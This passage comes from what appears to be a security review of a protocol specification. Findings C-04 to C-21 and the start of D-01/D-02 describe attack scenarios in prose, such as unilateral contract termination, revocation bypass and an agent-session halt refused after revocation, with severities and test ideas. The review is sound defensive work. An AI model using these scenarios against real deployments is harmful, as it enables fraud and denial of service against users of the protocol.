- **Anchors:** SPEC-05:L63 (checks are confirmation plus exact compiled-script match only); L64-L69 (the script decides the termination type); L76 (ii) the slice is "every party-controlled key in `contract.seal.script_policy` (… `keys.a`/`keys.b` of `arbiter_or_both`)", with no `keys.arbiter` and no key-to-party mapping; L78 (ECDSA `keys.arbiter` is forbidden only for signing statements); L79 ((a) detached `both_together` is forbidden because it "cannot prove all-party mutual termination"; (b) designated issuer); L80 ("the on-chain seal spend alone terminates the contract"); L70. SPEC-02:L99 (x-coordinates disjoint only inside one script); `common.schema.json#/$defs/ContractSealScriptPolicy`.
- **Attack:** The drafter P builds one of: `arbiter_or_both{a = P_k1, b = V_k, arbiter = P_k2}`, where P_k2 equals P's `owner_policy` key or is any undisclosed P key; `both_of_2{P_k1, P_k2}`, with V's key absent; an N≥3-party contract with a 2-key template; or a seal outpoint reused across two contracts or taken from one of P's routine UTXOs. `verify_contract_assents` passes, because only the BIP-340 `arbiter_signing_policy` is checked. Later P spends through the arbiter branch, or the "both" branch using its own two keys. That writes a durable contract closure, and every grant ends (for example, a rental).
- **Property violated:** The script-derived semantics: `arbiter` means a neutral third party and `both_together` means mutual consent.
- **Why the spec permits it:** The neutrality machinery checks only the off-chain evidentiary signer. The on-chain authority, which per L80 actually terminates, is never mapped to parties or checked for overlap.
- **Expected vs required verifier behaviour:** Expected: `CONTRACT_TERMS_MISMATCH` or `WIRE_SIGNATURE` when `keys.arbiter` overlaps party keys, or when the a/b keys don't map one-to-one to distinct parties. Required by the text: ADMIT, and the later unilateral spend terminates the contract.
- **Severity guess:** HIGH. This is a unilateral termination path, and the spec's mechanical neutrality check gives false assurance.
- **Phase-2 test idea:** Run `contract_assents` with (i) `keys.arbiter` x-coordinate equal to `parties[0].name_pin.owner_policy` and (ii) `both_of_2` keys both from `parties[0]`; expect REFUSE. Then run the `termination` runner with an arbiter-branch `spend_txid` signed by P's key and check the closure.

### C-05 An SMT leaf that points to an *invalid* state record: the decision table has no fail-closed rule (holder omits `state_record_inclusion` after a key rotation)
- **Anchors:** SPEC-05:L109 (decision table: absent→admit; valid revocation→`LOG_ENTRY_REVOKED`; valid reinstatement→admit iff allowed); L211 (the presenter "MAY" supply `state_record_inclusion`; checks fall back to `h_head`; only "`CRED_ISSUER_CLOSED`, `LOG_COMPROMISED`, `JOURNAL_LOST`, and `JOURNAL_FENCED`" propagate unconditionally); L126 ("active revocation"); runner `LogCtx` (`state_record` and `state_record_inclusion` are optional, plus an empty-object probe); PROFILE-artifact:L35 (`act_state_inclusion` / `target_state_inclusion` optional).
- **Attack:** The holder of revoked credential X, whose revocation R was signed under K1 before the issuer rotated `link.cred` to K2, presents the included SMT proof plus R and omits `state_record_inclusion`. R is checked at `h_head` against K2 and fails with `WIRE_SIGNATURE` or `NAME_ROLE_CHANGED`. Neither code is on the unconditional list, so an implementation may treat R as "not a valid revocation" and ADMIT. Variants: omit `state_record` entirely; send the empty-object inclusion probe; use an R introduced two handovers back, where L211 only defines a one-hop `pred_term`.
- **Property violated:** A revoked item must never admit, and refusal must not depend on evidence the presenter may choose to omit.
- **Why the spec permits it:** The table covers only *valid* records, while the evidence that would validate R is optional for the presenter.
- **Expected vs required verifier behaviour:** Expected: any `included` leaf whose record cannot be validated fails closed (`LOG_ENTRY_REVOKED` or the validation error). Required by the text: unspecified, so implementations diverge and some may fail open.
- **Severity guess:** HIGH if any conforming implementation fails open, because any routine rotation then gives holders a revocation bypass.
- **Phase-2 test idea:** In the `credential` runner, revoke X under K1, rotate to K2 and advance the head, then present the included proof plus R without inclusion, and again without `state_record`. Expected: REFUSE; ADMIT is a bug. Repeat for `act:` and `target:` in `notary_act` and `artifact_ticket`.

### C-06 Mode 2 assumes batch items are applied to the SMT in the same checkpoint but never states that rule, never validates `revocation`, and the rule is unsatisfiable at a handover's `seq == 1` (kill switch for honest operators)
- **Anchors:** SPEC-05:L219 (`cp_b` "is `cp_a` or a descendant"; 2a absent; 2b equal or lower `state_seq` with a different `content_addr`); L186 (batch items 0x01/0x02/0x03); L173 (the only rule is ≤1 transition per key per checkpoint); L193 and L229 (a successor's `seq == 1` has `denials_root == predecessor_terminal_denials_root` and "performs zero SMT state transitions"). No sentence validates the `revocation`'s signature, issuer, `log_id` or role. Schema `#/$defs/LogFraudProof/oneOf/0` (`cp_a` and `cp_b` both required and may be the same checkpoint).
- **Attack:** (a) The operator pipeline batches a valid pending revocation R into successor L1's `seq == 1` and applies it at seq 2. A watcher submits Mode 2a with `cp_a = cp_b = L1 seq1`, giving `LOG_COMPROMISED`. (b) An HA pair or a retry produces two valid revocations R1 and R1' (`state_seq = 1`, same key). R1 is applied at cp5 and R1' is merely batched at cp9. Mode 2b (`rec_b = R1`, equal `state_seq`, different content) gives CLOSE, although X was never un-revoked. (c) An invalid or foreign revocation is batched and correctly not applied; Mode 2a gives CLOSE.
- **Property violated:** Fraud proofs must convict only contradictions the operator signed.
- **Why the spec permits it:** The coupling is implied only by Mode 2 allowing `cp_b == cp_a`. It is absent from the operator MUST list, impossible to satisfy at handover `seq == 1`, and Mode 2 trusts the unvalidated record's `state_seq` and denial key.
- **Expected vs required verifier behaviour:** Expected: REFUSE. Required by the text: CLOSE.
- **Severity guess:** HIGH impact with medium-low likelihood: a whole log is killed by plausible pipeline or HA behaviour.
- **Phase-2 test idea:** Three `log_fraud` fixtures for (a), (b) and (c). Expected: REFUSE.

### C-07 `h_formation` can be chosen by the presenter (duplicable `0x07`, silent fallback, caller `anchor_height`, seal confirmation timed by the funder), which revives the H-XM-01 neutrality DoS and splits verifiers
- **Anchors:** SPEC-05:L71 ("Deterministic contract formation height … identical across Python/Go/Rust"); L72 ("when supplied & confirmed on the active chain"); L73 ("when explicitly supplied to `verify_contract_assents`"); L74-L75 (seal height, then tip fallback); L58 (`0x07` commits only `contract_id` and needs no authorization); L63 ("created **before** parties sign" is never checked); L78 and L92. Runner-contract: `termination` and `verdict` take an optional `contract_anchor_txid`; `contract_assents` takes a free `anchor_height`. Registry: `opreturn-actions.json` entry `0x07`.
- **Attack:** After formation, breaching party P adds the honest arbiter's or moderator's x-only key to its `owner_policy` (as a 1-of-2 with its own key) or to a dormant `link.grant {"p": H}`. Anyone then broadcasts a fresh `0x07(contract_id)` at h*. P supplies `contract_anchor_txid = h*`, so `h_formation = h*`, and the honest arbiter's termination and every moderator verdict fail with `WIRE_SIGNATURE`. The honest side, supplying the original anchor or none, gets ADMIT. Variants: an invalid or unconfirmed txid silently falls through to step 3 or 4; the seal funder delays broadcasting the seal transaction so step 3 lands after its key change; unsealed contracts track the moving tip.
- **Property violated:** The formation height should be deterministic and immune to manipulation by a breaching party (the stated goal of D26-FORK-2).
- **Why the spec permits it:** The cascade inputs are optional presenter fields, step 1 accepts *any* confirmed `0x07`, and steps that don't apply fall through instead of refusing.
- **Expected vs required verifier behaviour:** Expected: `h_formation` is the earliest authenticated anchor or seal height, the same for every bundle, and an invalid supplied anchor is refused. Required by the text: the result depends on the bundle.
- **Severity guess:** MEDIUM. Dispute evidence verifies either way depending on what is supplied, and the DoS against an honest arbiter is back.
- **Phase-2 test idea:** Evaluate one contract with one termination and one verdict under: no anchor; the original `0x07`; a late `0x07` after P's key change; a garbage txid. Expected: identical results.

### C-08 Provisional gossip veto: superseded, maximum-`state_seq` or foreign-log revocations cannot be overridden (permanent artifact DoS by any relayer)
- **Anchors:** PROFILE-artifact:L30 (notary gossip matched "across ANY mempool or maturing handover successor epoch"; override only if `gossip.log_id in valid_log_ids` AND `head_state_seq > gossip.state_seq`, taken from that notary's verified fresh head); L36; L39 (`absent_notary_proof` only for notaries with a pinned log); L27 (`log_id` optional). `log.schema.json#/$defs/LogRevocation` (`state_seq` up to 2^53−1, no expiry; wire steps are chain-independent).
- **Attack:** (a) Anyone replays trusted notary N's old `target:<T>|*` revocation (state 1) after N reinstated T (state 2). If N is absent from the ticket, or N is unpinned and so cannot present an absent-notary proof, no fresh head exists and the veto stands. (b) The gossip comes from N's retired or parallel log, outside `valid_log_ids`, so it can never be overridden. (c) A buggy or compromised key signs `state_seq = 2^53−1`, which no log can ever exceed. (d) Gossip signed by a `0x0b`-broken but not yet rotated key still vetoes.
- **Property violated:** Liveness and correct reinstatement for honest releases.
- **Why the spec permits it:** The override needs evidence the protocol gives presenters no way to supply, and matching ignores lineage, age, `state_seq` plausibility and chain binding.
- **Expected vs required verifier behaviour:** Expected: stale, out-of-lineage or implausible gossip is ignored or overridable. Required by the text: `ARTIFACT_POLICY_DENIED` indefinitely.
- **Severity guess:** MEDIUM. Honest releases can be censored by replaying public data.
- **Phase-2 test idea:** `artifact_ticket` with `provisional_revocations` set to each of (a)-(c) for an unpinned trusted notary. Expected: ADMIT or an override is possible; DENIED confirms.

### C-09 `anchor_height` and `anchor_time` are unauthenticated inputs to `verify_assent` and `verify_contract_assents` (freshness, `h_anchor`, `h_formation`)
- **Anchors:** SPEC-05:L43 step (4) (only a pairing check); L46-L52 (freshness measured against the anchor block time); L45; L59; L73; CONFORMANCE:L44 (verifiers "MUST NOT accept … block heights … from the presenter"); runner `assent` and `contract_assents` (`anchor_height` and `anchor_time` are free `Uint53` values and the txid is optional).
- **Attack:** A holds B's assent, signed 6 months ago. A anchors `content_addr(assent)` via `0x01` now, which anyone can do. A then calls `verify_contract_assents` with `anchor_height = tip`, `anchor_time = B.issued_at + 1h` and no `contract_anchor_txid`. The `h_assent ≤ h_anchor` and freshness checks pass, and B is bound to a contract it abandoned. The same lever selects the `h_formation` and roster height.
- **Property violated:** Assent freshness (the 72h window) and anchor authenticity.
- **Why the spec permits it:** The only rule is that `anchor_height` and `anchor_time` must be supplied together. Nothing requires them to be derived from a verified `0x07`, `0x01` or `0x02` transaction in these entry points.
- **Expected vs required verifier behaviour:** Expected: derive both from a verified transaction, or refuse. Required by the text: the caller's values are accepted.
- **Severity guess:** MEDIUM. It contradicts CONFORMANCE §2.5 and is exploitable wherever the call is exposed to bundle-supplied values.
- **Phase-2 test idea:** Run the `contract_assents` runner as above. Expected: REFUSE.

### C-10 Race between a guardian halt and a `0x07` anchor: `guardian_slot` closures are scoped by the verifier's local `observed_height`, so warm and cold verifiers split permanently on ward contracts
- **Anchors:** SPEC-04:L104 ("ONLY a durable `guardian_slot` closure with `observed_height <= limit_h` halts the slot"); SPEC-05:L45 (historical evaluation at `h_anchor`); SPEC-02:L301 (a mempool spend means revoked, with a durable closure).
- **Attack:** A disposer broadcasts a halt of compromised guardian G, which sits in the mempool at tip h1. Colluders (G plus the counterparty) get the contract's `0x07` confirmed at `h_anchor ≥ h1` before the halt confirms at h2 > `h_anchor`, by pinning the halt or outbidding it. Stateful verifier V1, which saw the mempool halt, refuses with `GUARDIAN_INACTIVE`. Cold verifier V2 sees the slot active at `h_anchor` and admits, permanently.
- **Property violated:** Verifier consistency, and guardian revocation at mempool speed.
- **Why the spec permits it:** The closure is scoped by when the verifier observed it, while historical evaluation uses chain state at `h_anchor`.
- **Expected vs required verifier behaviour:** Expected: one deterministic answer for every verifier. Required by the text: V1 refuses and V2 admits.
- **Severity guess:** MEDIUM. Verifiers disagree permanently about whether a ward is bound.
- **Phase-2 test idea:** Run `contract_assents` twice: once with a `JournalSeed` closure at `observed_height = h1` and once with no journal, on a chain where the halt confirms at h2 > `h_anchor`. Compare.

### C-11 The maturing-successor grace window plus an anyone-can-spend `P2A` lets a revoked item be admitted for a window the attacker can extend
- **Anchors:** SPEC-05:L183 (the previous head "MUST continue to be accepted" while the successor is in the mempool or still maturing); L180 ("optional `P2A` anchors MUST be placed at `vout >= 2`"); L256; SPEC-02:L324 (P2A; nVersion 3 is not mandated for `0x14`). There is no gossip deny-wins in `verify_credential` or `verify_notary_act`.
- **Attack:** The issuer publishes cp_{k+1} revoking X in a version-2 transaction with a `P2A` output. The holder pins it (a large low-feerate child on the `P2A`, or a chain of descendants) and keeps presenting cp_k as the head, which is admitted. Even without pinning, admission continues for `required_depth − 1` blocks after confirmation.
- **Property violated:** Timely revocation and deny-wins for a known pending revocation.
- **Why the spec permits it:** The grace is unconditional, and the verifier is not required to read the successor's denial state.
- **Expected vs required verifier behaviour:** Expected: deny if the pending successor revokes the key. Required by the text: admit.
- **Severity guess:** MEDIUM. The window is bounded only if the optional heartbeat is configured.
- **Phase-2 test idea:** `credential` runner where `(cp_k, 1)` is spent by an in-mempool `0x14` transaction that revokes X.

### C-12 The neutrality slice is exponential and fails closed when any former guardian's name does not resolve (DoS against arbiter and moderated contracts)
- **Anchors:** SPEC-05:L76 ("all 1..len(pks) thresholds & non-empty subsets of `cand_pol.pks`"; "ALL historical guardians … failing closed if `resolve_name(..., at_height=h_formation)` fails"); L92. SPEC-03:L43 bounds subset enumeration (sizes 2..|R|−1 when |R|≤8, only sizes 2 and |R|−1 when |R|≥9). `ThresholdPolicy.pks` allows up to 32 keys.
- **Attack:** (a) A drafter uses a 32-key `arbiter_signing_policy` and some party uses a dormant `link.grant`. Each check then needs about 6.9e10 hashes, so verifiers hang, or cap the work and diverge. (b) Any former guardian of a ward party lets its name expire, or pushes it past 16,384 updates, so every future arbiter or moderated contract with that ward becomes unverifiable.
- **Property violated:** Bounded verification cost, liveness, and consistency between SPEC-03 and SPEC-05.
- **Why the spec permits it:** SPEC-05 L76 requires every non-empty subset (SPEC-03 L43 bounds this) and makes any failed historical-guardian `resolve_name` fail closed.
- **Expected vs required verifier behaviour:** Expected: subset enumeration bounded as in SPEC-03 L43, and former-guardian resolution failures not fatal. Required by the text: full enumeration, and refusal whenever any historical guardian fails to resolve.
- **Severity guess:** MEDIUM.
- **Phase-2 test idea:** Time `contract_assents` with arbiter policies of 16, 20 and 24 keys plus a dormant pin; and a ward fixture with an expired former guardian.

### C-13 Gaps in TEA historical-item scope: a pre-TEA suffix is required but forbidden, and `anchor_target_cp` is undefined once a non-terminal TEA log hands over
- **Anchors:** SPEC-05:L162 (ii) (requires an "authenticated pre-TEA `predecessor_chain` suffix … with zero trailing entries"); L164 ("trailing entries … strictly below `TrustedEpochAnchor` MUST fail closed"); L169; L162 (i) (defines `anchor_target_cp` only for the same epoch or a terminal anchor). Runner `LogCtx` has a single `predecessor_chain`; `StateRecordInclusion` has none.
- **Attack:** Lineage L0→L1→L2 with the TEA at L2 seq3. Verifying, without a journal, an item from L0 or a state record introduced in L1 needs the suffix [L1_term, L0_term], which stop-at-TEA rejects. Implementations either refuse or accept, and so diverge. Second case: the TEA is non-terminal at L0 seq5, L0 later terminates at seq9 and the head is in L1; for an item at L0 seq3, `anchor_target_cp` is undefined.
- **Property violated:** The TEA must "NEVER" block historical items (D24-FIX-02), and implementations must agree.
- **Why the spec permits it:** The suffix that L162 (ii) requires is exactly what L164's stop-at-TEA rule rejects, and L162 (i) defines no target for the second case.
- **Expected vs required verifier behaviour:** Expected: historical items in pre-TEA epochs verify cold. Required by the text: contradictory, so they refuse or diverge.
- **Severity guess:** MEDIUM. Historical credentials become unavailable under recommended TEA deployments.
- **Phase-2 test idea:** `credential` runner without a journal, with and without the suffix appended; plus the second scenario.

### C-14 One `head_inclusion_proof` / `head_consistency_proof` slot is claimed by the TEA continuity, stateful-jump and superfluous-proof rules at once (TEA added below a journal head not verified against it)
- **Anchors:** SPEC-05:L165 (with an anchor supplied and `prev_head.max_seq ≥ anchor.seq` without a matching `tea_verified_at`, proofs are required for the *anchor*); L202 (superfluous proofs are checked against "the highest-seq eligible base candidate"; idempotent rule); L203 (the jump rule needs proofs for *prev_head*; only the `prev_head < anchor < cp` case is documented).
- **Attack:** The journal head is seq40 with no `tea_verified_at`, and policy adds a TEA at seq30. When a presenter submits seq41, or re-submits seq40, the anchor proofs (leaf 29) are checked against prev_head (leaf 39), or rejected as idempotent. Result: deadlock, or a result that depends on the implementation.
- **Property violated:** Availability and determinism.
- **Why the spec permits it:** Both rules write to the same proof fields, and the spec documents only the `prev_head < anchor < cp` combination.
- **Expected vs required verifier behaviour:** Expected: one documented, satisfiable proof combination. Required by the text: ambiguous.
- **Severity guess:** MEDIUM.
- **Phase-2 test idea:** `log_checkpoint` runner with `JournalSeed` head 40 and TEA 30, trying the proof combinations (anchor proofs plus `reorg_prev_*`, prev_head proofs only, idempotent seq40).

### C-15 `0x0b` frames take effect at depth 1 with durable closures, and the order of fraud versus freeze processing splits verifiers forever
- **Anchors:** SPEC-05:L111-L118 (no depth rule for `0x0b`; durable `CRED_ISSUER_CLOSED` and `log_seal` closures); L214; L240; SPEC-02:L271; SPEC-06:L211.
- **Attack:** (a) A `0x0b` at depth 1 is reorged out, or the owner races a double-spend; stateful verifiers keep the closures and cold verifiers don't. (b) V1 processes a fraud proof before a backdated `0x0b(log_seal)` confirms, so 100% of items are closed; V2 processes it after, so only items at `h_c` or later are frozen. Items before `h_c` are dead at V1 and valid at V2.
- **Property violated:** Agreement between verifiers.
- **Why the spec permits it:** No depth rule applies to `0x0b`, closures are durable and survive reorgs, and the fraud outcome depends on whether the freeze has already been seen.
- **Expected vs required verifier behaviour:** Expected: the same outcome regardless of observation order. Required by the text: an order-dependent result.
- **Severity guess:** LOW.
- **Phase-2 test idea:** Run with the `0x0b` present and absent in the journal and chain; then submit the fraud proof before and after the freeze.

### C-16 Freeze boundary cases: a handover-terminal frozen head versus heartbeat, a log-scoped freeze older than the scoped log, and `h_cp1 == h_seg` in the same block
- **Anchors:** SPEC-05:L117(b), L183 and L148 (a frozen head stops heartbeat) against L206 (a handover-terminal head "MUST continue enforcing `heartbeat_max_blocks`"); L114; L112 and L170 (strict `log_root_height < h_seg`).
- **Attack:** (a) The last checkpoint before `h_c` is a handover terminal; if the heartbeat still applies, every pre-`h_c` item expires. (b) `0x0b(log_seal, log_id = L1, h_c)` with `h_c` earlier than L1's seq1: the frozen log has no head, and L0's terminal is superseded, so L0 items cannot be verified. (c) The victim's `seq == 1` lands in the same block as the theft: the thief's freeze applies, and the unconditional custody check is skipped.
- **Property violated:** "Preserving all historical items confirmed `< h_c` permanently" (L117b), and the theft isolation of logs rooted before `h_seg`.
- **Why the spec permits it:** The heartbeat-exemption and handover-heartbeat rules conflict; a scoped freeze earlier than the log's seq1 has no defined head; `<` versus `<=` at `h_seg` is unspecified for the same block.
- **Expected vs required verifier behaviour:** Expected: pre-`h_c` items stay verifiable and a same-block log rooted with the theft stays protected. Required by the text: conflicting rules, with expiry or unverifiable items possible.
- **Severity guess:** LOW.
- **Phase-2 test idea:** One fixture for each of (a), (b) and (c).

### C-17 The TEA's `log_root_height` is trusted but never checked against the chain on the TEA path, yet it decides post-theft freeze scope and unconditional custody enforcement
- **Anchors:** SPEC-05:L162 ("zero pre-anchor ledger lookups"); L163 item 1 (cross-checked only "whenever encountered directly"); L112; L128 and L170 ("pre-`h_seg` TrustedEpochAnchor" is undefined).
- **Attack:** A TEA distributed through governance carries `log_root_height ≥ h_seg`, through a typo or a malicious pin. TEA verifiers then apply the thief's post-break freeze and skip the unconditional custody check, while cold verifiers do neither.
- **Property violated:** The freeze scope and custody isolation must match cold verification.
- **Why the spec permits it:** The TEA path never reaches the root `seq == 1` transaction, so the cross-check in L163 never runs.
- **Expected vs required verifier behaviour:** Expected: a security-critical TEA height is checked against the chain. Required by the text: trusted as-is.
- **Severity guess:** LOW.
- **Phase-2 test idea:** `credential` runner with an altered TEA `log_root_height` versus a cold run.

### C-18 An honest reorg forces the operator to re-sign a checkpoint (the issuer pin is inside `checkpoint_state_id`), which the journal detects as `LOG_COMPROMISED`
- **Anchors:** SPEC-05:L174 (the operator MUST re-broadcast the identical `checkpoint_state_id`); L190 (`checkpoint_state_id` excludes only `prev_log_outpoint`); `LogCheckpoint.payload.issuer` (`RoleIssuerPin`); L176; L205.
- **Attack:** A reorg deeper than `required_depth` reorders or replaces the issuer's rotation update relative to the persisted cp_k. The original cp_k is now invalid at its new height, the issuer pin has to change, and the state id changes; stateful verifiers then close the log, or else the log halts.
- **Property violated:** Honest operators survive reorgs.
- **Why the spec permits it:** `checkpoint_state_id` covers the issuer pin, which depends on the name state at confirmation, yet L174 requires the identical state id after a reorg.
- **Expected vs required verifier behaviour:** Expected: an honest re-anchor survives. Required by the text: `LOG_COMPROMISED` in stateful verifiers.
- **Severity guess:** LOW.
- **Phase-2 test idea:** Journal head cp_k; on a re-orged chain, present cp_k' with a different issuer pin.

### C-19 `verify_termination` is non-monotonic in confirmation depth and checks statements against live keys; the effect of a detached termination is undefined
- **Anchors:** SPEC-05:L80 (a mempool spend is accepted, a confirmed spend needs `≥ operator_min_depth`); L79 (statements are checked against the live `link.grant`); SPEC-02:L301; runner `termination`.
- **Attack:** The same spend gives ADMIT (with a closure) while in the mempool, `CHAIN_DEPTH_INSUFFICIENT` at 1 confirmation, and ADMIT again once deep enough. A valid `0x08` statement becomes `WIRE_SIGNATURE` after the party rotates its key. Whether a detached `either_party` or `arbiter` statement closes the contract varies by implementation.
- **Property violated:** Deterministic, monotonic termination evidence.
- **Why the spec permits it:** L80 accepts mempool spends but requires depth for confirmed ones, L79 checks against live keys, and no effect is defined for detached terminations.
- **Expected vs required verifier behaviour:** Expected: once accepted, a termination stays accepted. Required by the text: depth- and time-dependent results.
- **Severity guess:** LOW.
- **Phase-2 test idea:** One termination evaluated at 0, 1 and N confirmations.

### C-20 The `0x03` verdict anchor is not bound to a grant-seal spend, the verdict chain is checked only one hop back, and `tip_height` is unchecked
- **Anchors:** SPEC-05:L94; registry `opreturn-actions.json` entry `0x03` ("inside a grant-seal spend"); L92; `contract.schema.json#/$defs/Verdict/properties/payload/properties/tip_height`.
- **Attack:** The moderator anchors `0x03` in an arbitrary transaction, so the "anchored verdict" verifies although the grant seal is unspent. The moderator can also fork the ordinal chain for different audiences and backdate `tip_height`.
- **Property violated:** Verdict evidence integrity.
- **Why the spec permits it:** L94 requires only confirmation, Witness Profile W and depth for the `0x03` transaction, and L92 checks just one previous verdict.
- **Expected vs required verifier behaviour:** Expected: the `0x03` must sit inside a grant-seal spend. Required by the text: any confirmed transaction is accepted.
- **Severity guess:** LOW.
- **Phase-2 test idea:** `verdict` runner with an `anchor_txid` that does not spend the seal.

### C-21 The persisted log-head schemas disagree with the prose
- **Anchors:** SPEC-05:L196 (`checkpoint_id`, `checkpoints_peaks` and `cumulative_entries_count` are mandatory), L180 (`next_log_vout` is const 1), L184. Runner `LogHeadSeed` leaves those, plus `terminal` and the issuer fields, optional, and `confirmed_height` may be 0. `invocation.schema.json#/$defs/JournalEntry` log-head allows `next_log_outpoint.vout` of 0 or 1.
- **Attack:** Seeded or journal heads missing these fields default differently across implementations, so a terminal head may be treated as continuable or count checks may be skipped.
- **Property violated:** Deterministic warm-path checks.
- **Why the spec permits it:** The prose makes these fields mandatory, while the seed and journal schemas leave them optional or wider.
- **Expected vs required verifier behaviour:** Expected: fields the prose makes mandatory are required by the schemas. Required by the text: the schemas accept heads without them.
- **Severity guess:** LOW.
- **Phase-2 test idea:** `log_checkpoint` runner with seeds that omit `terminal` or `cumulative_entries_count`.

### Defended (no-exploit) observations
- Replaying a checkpoint across a log, chain or epoch fails: the payload binds network, genesis, role, issuer, `log_id`, `genesis_seal_outpoint` and seq, and `log_id` is a tagged hash over the same fields plus the predecessor pair (SPEC-05:L160, L168).
- On-chain same-seq equivocation or split view is impossible because the `vout 1` chain is single-use; reorg cases are caught by the journal comparing `checkpoint_state_id` (L174, L184, L201, L205).
- Second preimages and leaf/node confusion fail: all three trees tag leaves, nodes and empty values separately, and RFC 9162 leaves are bound to their index with `uint64_be(i+1)` (SPEC-02:L281-L283; SPEC-05:L186, L192, L208).
- Out-of-range or padded proofs fail: batch `leaf_index` and step length are bounded, `checkpoints_proof` index and size are pinned by the verifier, and consistency proofs with `m == 0`, `m > n` or trailing hashes are invalid (L186, SPEC-02:L287, L162, L165, L202).
- Spending a permanent-EOL `P2A` to fabricate a successor fails: `P2A` is rejected as a continuation, and Mode 4 checks the handover fields first (L182, L233).
- A non-operator cannot fork or hijack a handover: the successor's genesis must be the single-use `(T_handover, 1)`, and the issuer is bound into `log_id` (L181, L193).
- Forging a shadow pre-TEA epoch fails: `log_id` is recomputed unconditionally, which pins `genesis_seal_outpoint` (L162(ii)).
- Corrupted catch-up proofs from a presenter cannot close a log: they give a non-closing `CHAIN_FRAME_INVALID` with zero journal writes (L201, L204).
- A structured `L1_zombie` cannot be faked: conviction needs a genuine L1 signature and seven binding checks (L233).
- A smuggled `origin_bundle` cannot fake a Mode 4 failure: bundle errors are non-closing (L238).
- Malformed root-genesis raw hex cannot close an arbitrary `log_id`: `cp_next_raw_hex` requires `cp_prev` (L232, schema `dependentRequired`).
- Mode 3 does not convict an unchanged leaf or an honest multi-hop jump: the `content_addr` equality guard and `1 ≤ state_seq ≤ delta` cover these (L222, L225).
- A backdated `0x0b(role)` cannot convict an honest Mode 2c/3 log because `inclusion_height < h_intro` is strict (L230(iii)).
- A thief's post-break `0x0b` with `h_c < h_seg` is inert, and logs rooted before `h_seg` are protected by `min_log_root_height` (L112, SPEC-02:L156), apart from the C-01 and C-16 routes.
- A new log started after a theft cannot backdate itself through an old UTXO, because `log_root_height` is the seq1 height `h_cp1` rather than the funding height (L112).
- Retired or `0x0b`-broken keys cannot backdate assents: assents must be anchored on chain at `h_assent ≤ h_anchor`, and the cutoff is evaluated at `h_anchor` (L59, L45).
- Guardian approvals cannot be replayed across slots or objects: each signs a slot-bound digest over `signing_digest(payload)` (`common.schema.json#/$defs/GuardianApprovals`, SPEC-04:L86).
- An unauthenticated caller cannot persist `CRED_ISSUER_CLOSED`: `WIRE_SIGNATURE` is checked strictly before `0x0b` (L128 6f).
- A `contract-ruling` with outcome "terminated" is evidentiary only and ends nothing (L144).
- The revocable split (`resolve_height = tip`, `cutoff_height = h_anchor`, D27-FORK-3) showed no new gap: resolving the role at tip already kills objects under rotated or broken policies (L108, L128, L253).
- Third parties cannot forge notary gossip: it needs a live `link.notary` signature (PROFILE-artifact:L30).
- The cross-epoch `delta` handles the zero-transition handover seq1 correctly, so it causes no false Mode 3 conviction (L217, L229).

---

## D — Grants, Delegation, FencedJournal, Optional Modules & Release Gate (sub-reviewer D, verbatim)

### D-01 Emergency `halt` is not fail-open: closing the grant/contract freezes a running `agent/session` in place
- **Anchors:** `profiles/PROFILE-agent-v1.md:104,106-107,18`; `spec/SPEC-06-grants-and-delegation.md:45` (seal spend closes grant), `:142` (Step 5 journal), `:156` (Step 8 config hash, "ALL `agent/session` operations `start`/`checkpoint`/`halt`"), `:159-163` (Steps 10a/10c window & seal), `:170` (Step 12 re-bracket, `CHAIN_TIP_STALE`), `:215` (2 h `JOURNAL_FENCED` attended-recovery wait); `schemas/profile-agent.schema.json` `$defs/AgentSessionArgs` (required = `op, session_slot, config_sha256`; `max_wall_sec` optional); `registry/actions.json:189-206` (`agent/session` `required_quotas` = only `count/starts`).
- **Attack:** Grantee R (or a rogue agent runtime acting through R's key) sends `agent/session op=start` under a contract-bound grant whose capability has no `seallink/duration` quota. `max_wall_sec` is then optional, so the run has no protocol bound. The issuer sees misbehaviour and spends the grant seal, or spends the contract seal / lets `not_after_height` pass. From then on every `halt` refuses (`SEAL_SPENT` / `GRANT_WINDOW_CLOSED`) and the run continues. Halt is also refused in four other cases: the host's assembled runtime config drifts (the agent edits its own skills or tool allowlist, or the operator upgrades) → `CONTRACT_CONFIG_MISMATCH`; the node is >3600 s stale → `CHAIN_TIP_STALE`; the journal is in the 7200 s fence → `JOURNAL_FENCED`; the halt cap is used up → `QUOTA_EXCEEDED` (D-14).
- **Property violated:** The kill switch stays available, and revocation actually stops authority that was already exercised (FORK #4 intends `halt` to be "admitted even when quota `max == "0"`").
- **Why the spec permits it:** "Before executing ANY `agent/session` operation (`op ∈ {"start","checkpoint","halt"}`), the host MUST compute the hash … and require exact equality …" (PROFILE-agent:104). Revocation only "closes the grant at mempool speed (`SEAL_SPENT`)" (SPEC-06:45), which acts on *future admissions*. No sentence in SPEC-06, SPEC-07 or PROFILE-agent obliges a host to terminate runs started under a grant or contract that is later closed or expired. The only in-band stop (`halt`) runs the full fail-closed §4 pipeline.
- **Expected vs required:** Expected: closing the grant or contract MUST terminate every run it started, or `halt` MUST be admitted on an authenticated-but-revoked/expired grant and be exempt from config-hash, freshness and fence gates. Required by the text: `halt` is refused, and no termination is mandated.
- **Severity guess:** HIGH. This bypasses `halt`, and authority keeps running after revocation, through a path the spec presents as the emergency mechanism.
- **Phase-2 test idea:** Vector: `start` (executed, no duration quota) → mempool spend of the grant seal → `halt` (expect `SEAL_SPENT`). Repeat with `runtime_config_sha256 != contract.config_sha256`, `tip == not_after_height`, stale tip, and a journal in recovery wait. Check whether the reference verifier has any "terminate on closure" hook or test.

### D-02 Attended "start-anew" recovery forgets settled usage and mempool-witnessed closures, so the budget can be spent twice after a restore
- **Anchors:** `spec/SPEC-06-grants-and-delegation.md:201` ("MUST guard against backup-restore"), `:212-214` (witness ahead → `JOURNAL_FENCED`), `:215-218` (the only post-recovery invariants), `:219` (replay restores balances only from persisted entries), `:211` (`enabled_modules` → `JOURNAL_LOST` on replay), `:203` (closures written only on authenticated requests); `schemas/invocation.schema.json:877-890` (`recovery`: "Attended start-anew recovery epoch boundary"); `spec/SPEC-02-ledger-and-names.md:301`.
